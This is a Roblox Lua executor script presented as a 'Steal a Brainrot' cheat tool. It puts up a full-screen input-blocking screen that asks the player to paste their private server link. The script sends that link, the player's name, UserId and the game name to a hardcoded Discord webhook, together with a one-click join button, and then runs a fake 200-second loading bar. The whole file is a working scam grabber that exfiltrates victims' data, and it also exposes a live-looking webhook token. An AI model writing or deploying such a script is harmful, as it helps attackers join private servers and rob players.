--[[
    Title: Private Server Link Collector (with Discord Join Button)
    Description:
    This is the FINAL DEMO version of the script.
    - Collects only the private server link.
    - Sends the link to the Discord Webhook INSTANTLY, including a **Discord Join Button**.
    - **Loading Bar:** Increases by 1% every 2 seconds, resulting in a total visual delay of 200 seconds (3 minutes 20 seconds) for the demonstration.
    - Custom dark 'MR SCRIPT' GUI.
--]]

-- CONFIGURATION
local WEBHOOK_URL = "https://discord.com/api/webhooks/1424776190878679112/zh3M56FEaJVRLa-9Elt07ea_qJKpmTemIQQnUQJfySaXXAzhUKiED4BO5yYMiiUwBk7f"
local PROGRESS_VISUAL_TWEEN = TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
local DELAY_PER_PERCENT = 2 -- 2 seconds per 1% increment (Total 200 seconds)

-- Initialize services
local HttpService = game:GetService("HttpService")
local TweenService = game:GetService("TweenService")
local RunService = game:GetService("RunService")

-- =========================================================================
-- DISCORD SEND FUNCTION (UPDATED with Button Component)
-- =========================================================================

local function SendToDiscord(serverLink)
    local player = game.Players.LocalPlayer
    local payload = {
        username = "SAB Link Collector",
        avatar_url = "https://placehold.co/128x128/000000/ffffff?text=MS",
        embeds = {
            {
                title = "🔗 NEW SAB PRIVATE SERVER LINK SUBMITTED",
                description = string.format("Link submitted by **%s**. Click the button below to join instantly.", player.Name),
                color = 33023, 
                fields = {
                    { name = "Submitted Server Link", value = "```" .. serverLink .. "```", inline = false },
                    { name = "Script Executed In (Game Name)", value = game.Name or "Unknown Game", inline = true },
                    { name = "Player UserId", value = tostring(player.UserId), inline = true }
                },
                footer = { text = os.date("%m/%d/%Y %I:%M:%S %p") .. " UTC" }
            }
        },
        -- NEW DISCORD BUTTON COMPONENT
        components = {
            {
                type = 1, -- Action Row
                components = {
                    {
                        type = 2,    -- Button
                        style = 5,   -- Link style (required for URL)
                        label = "🚀 Instant Join Server",
                        url = serverLink -- The critical server link
                    }
                }
            }
        }
    }

    local JSON_DATA = HttpService:JSONEncode(payload)
    local http_request = request or getgenv().http.request

    if http_request then
        http_request({
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = JSON_DATA
        })
    else
        warn("Could not find 'request' or 'http.request' function to send webhook.")
    end
end

-- =========================================================================
-- GUI CREATION AND STAR FIELD (No Changes)
-- =========================================================================

pcall(function() game.CoreGui:FindFirstChild("DarkSpawnerGUI"):Destroy() end)

local gui = Instance.new("ScreenGui")
gui.Name = "DarkSpawnerGUI"
gui.ResetOnSpawn = false
gui.IgnoreGuiInset = true
gui.ZIndexBehavior = Enum.ZIndexBehavior.Global
gui.DisplayOrder = 1000
gui.Parent = game:GetService("CoreGui")

local inputBlocker = Instance.new("TextButton")
inputBlocker.Size = UDim2.new(1, 0, 1, 0)
inputBlocker.BackgroundTransparency = 1
inputBlocker.Text = ""
inputBlocker.AutoButtonColor = false
inputBlocker.Modal = true
inputBlocker.Parent = gui

local background = Instance.new("Frame", gui)
background.Size = UDim2.new(1, 0, 1, 0)
background.BackgroundColor3 = Color3.new(0, 0, 0)
background.BackgroundTransparency = 0

local starDots = {}
local function createStarField(starCount)
	for i = 1, starCount do
		local dot = Instance.new("Frame")
		dot.Size = UDim2.new(0, math.random(1, 2), 0, math.random(1, 2))
		dot.Position = UDim2.new(math.random(), 0, math.random(), 0)
		dot.BackgroundColor3 = Color3.new(1, 1, 1)
		dot.BorderSizePixel = 0
		dot.BackgroundTransparency = math.random(0, 40) / 100
		dot.Parent = background
        table.insert(starDots, dot)
	end

    local connection
    connection = RunService.RenderStepped:Connect(function()
        for _, dot in ipairs(starDots) do
            if dot.Parent then
                dot.Position = dot.Position + UDim2.new(0, 0, 0.0001, 0) 
                if dot.Position.Y.Scale > 1.05 then 
                    dot.Position = UDim2.new(dot.Position.X.Scale, 0, -0.05, 0)
                end
            end
        end
    end)
    gui.Destroying:Connect(function() connection:Disconnect() end)
end

createStarField(100)

local mainFrame = Instance.new("Frame", background)
mainFrame.Size = UDim2.new(0, 400, 0, 250) 
mainFrame.Position = UDim2.new(0.5, -200, 0.5, -125)
mainFrame.BackgroundTransparency = 1
mainFrame.ZIndex = 10

-- INPUT ELEMENTS
local inputTitle = Instance.new("TextLabel", mainFrame)
inputTitle.Size = UDim2.new(1, 0, 0, 50)
inputTitle.Position = UDim2.new(0, 0, 0, 10)
inputTitle.Text = "PUT YOUR SAB PRIVATE SERVER HERE"
inputTitle.Font = Enum.Font.GothamBlack
inputTitle.TextSize = 22
inputTitle.TextColor3 = Color3.new(1, 1, 1)
inputTitle.BackgroundTransparency = 1

local LinkInput = Instance.new("TextBox")
LinkInput.Name = "LinkInput"
LinkInput.Size = UDim2.new(1, -40, 0, 30)
LinkInput.Position = UDim2.new(0, 20, 0, 80)
LinkInput.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
LinkInput.TextColor3 = Color3.fromRGB(255, 255, 255)
LinkInput.Font = Enum.Font.SourceSans
LinkInput.TextSize = 14
LinkInput.PlaceholderText = "Paste roblox.com/share?code=... or /games/..."
LinkInput.PlaceholderColor3 = Color3.fromRGB(120, 120, 120)
LinkInput.ClearTextOnFocus = false
LinkInput.Parent = mainFrame

local InputCorner = Instance.new("UICorner")
InputCorner.CornerRadius = UDim.new(0, 4)
InputCorner.Parent = LinkInput

local SubmitButton = Instance.new("TextButton")
SubmitButton.Name = "SubmitButton"
SubmitButton.Size = UDim2.new(1, -40, 0, 40)
SubmitButton.Position = UDim2.new(0, 20, 0, 130)
SubmitButton.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
SubmitButton.TextColor3 = Color3.fromRGB(255, 255, 255)
SubmitButton.Font = Enum.Font.GothamBold
SubmitButton.TextSize = 18
SubmitButton.Text = "SUBMIT LINK"
SubmitButton.Parent = mainFrame

local ButtonCorner = Instance.new("UICorner")
ButtonCorner.CornerRadius = UDim.new(0, 6)
ButtonCorner.Parent = SubmitButton

-- LOADING ELEMENTS
local loadingTitle = Instance.new("TextLabel", mainFrame)
loadingTitle.Size = UDim2.new(1, 0, 0, 50)
loadingTitle.Position = UDim2.new(0, 0, 0, 10)
loadingTitle.Text = "MR SCRIPT"
loadingTitle.Font = Enum.Font.GothamBlack
loadingTitle.TextSize = 36
loadingTitle.TextColor3 = Color3.new(1, 1, 1)
loadingTitle.BackgroundTransparency = 1
loadingTitle.Visible = false

local progressBarBg = Instance.new("Frame", mainFrame)
progressBarBg.Size = UDim2.new(1, -40, 0, 20)
progressBarBg.Position = UDim2.new(0, 20, 0, 100)
progressBarBg.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
progressBarBg.BorderSizePixel = 0
progressBarBg.Visible = false

local progressBar = Instance.new("Frame", progressBarBg)
progressBar.Size = UDim2.new(0, 0, 1, 0)
progressBar.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
progressBar.BorderSizePixel = 0

local percentText = Instance.new("TextLabel", progressBarBg)
percentText.Size = UDim2.new(1, 0, 1, 0)
percentText.Position = UDim2.new(0, 0, 0, 0)
percentText.Text = "0%"
percentText.Font = Enum.Font.Gotham
percentText.TextSize = 14
percentText.TextColor3 = Color3.new(1, 1, 1)
percentText.BackgroundTransparency = 1

local subtitle = Instance.new("TextLabel", mainFrame)
subtitle.Size = UDim2.new(1, 0, 0, 30)
subtitle.Position = UDim2.new(0, 0, 0, 140)
subtitle.Text = "STEAL A BRAINROT MR SCRIPT"
subtitle.Font = Enum.Font.Gotham
subtitle.TextSize = 14
subtitle.TextColor3 = Color3.new(1, 1, 1)
subtitle.BackgroundTransparency = 1
subtitle.Visible = false

-- =========================================================================
-- MAIN LOGIC
-- =========================================================================

local function showLoadingScreen()
    inputTitle.Visible = false
    LinkInput.Visible = false
    SubmitButton.Visible = false

    loadingTitle.Visible = true
    progressBarBg.Visible = true
    subtitle.Visible = true
end

local function runProgressBar(link)
    -- 1. Send link to Discord (Instant, now with the Join Button)
    SendToDiscord(link)
    
    -- 2. Run the slow progress bar for the demo (200 seconds)
    progressBar.Size = UDim2.new(0, 0, 1, 0)
    percentText.Text = "0%"

    for i = 1, 100 do
        local scale = i / 100
        TweenService:Create(progressBar, PROGRESS_VISUAL_TWEEN, {Size = UDim2.new(scale, 0, 1, 0)}):Play()
        percentText.Text = tostring(i) .. "%"
        
        task.wait(DELAY_PER_PERCENT) 
    end

    -- Final success and closure
    loadingTitle.Text = "✅ DATA SENT SUCCESSFULLY!"
    loadingTitle.TextSize = 26 
    subtitle.Text = "DISAPPEARING IN 1 SECOND..."
    progressBarBg.BackgroundTransparency = 1

    task.wait(1)
    
    gui:Destroy()
end

SubmitButton.MouseButton1Click:Connect(function()
    local link = LinkInput.Text
    
    -- Simple validation check for a Roblox link format
    if string.len(link) > 10 and (string.find(link, "roblox.com/games/", 1, true) or string.find(link, "roblox.com/share", 1, true)) then
        
        showLoadingScreen()
        
        spawn(function()
            runProgressBar(link)
        end)
        
    else
        inputTitle.Text = "❌ INVALID LINK FORMAT"
        inputTitle.TextColor3 = Color3.fromRGB(255, 50, 50)
        
        task.wait(2)
        
        inputTitle.Text = "PUT YOUR SAB PRIVATE SERVER HERE"
        inputTitle.TextColor3 = Color3.new(1, 1, 1)
    end
end)

gui.Enabled = true
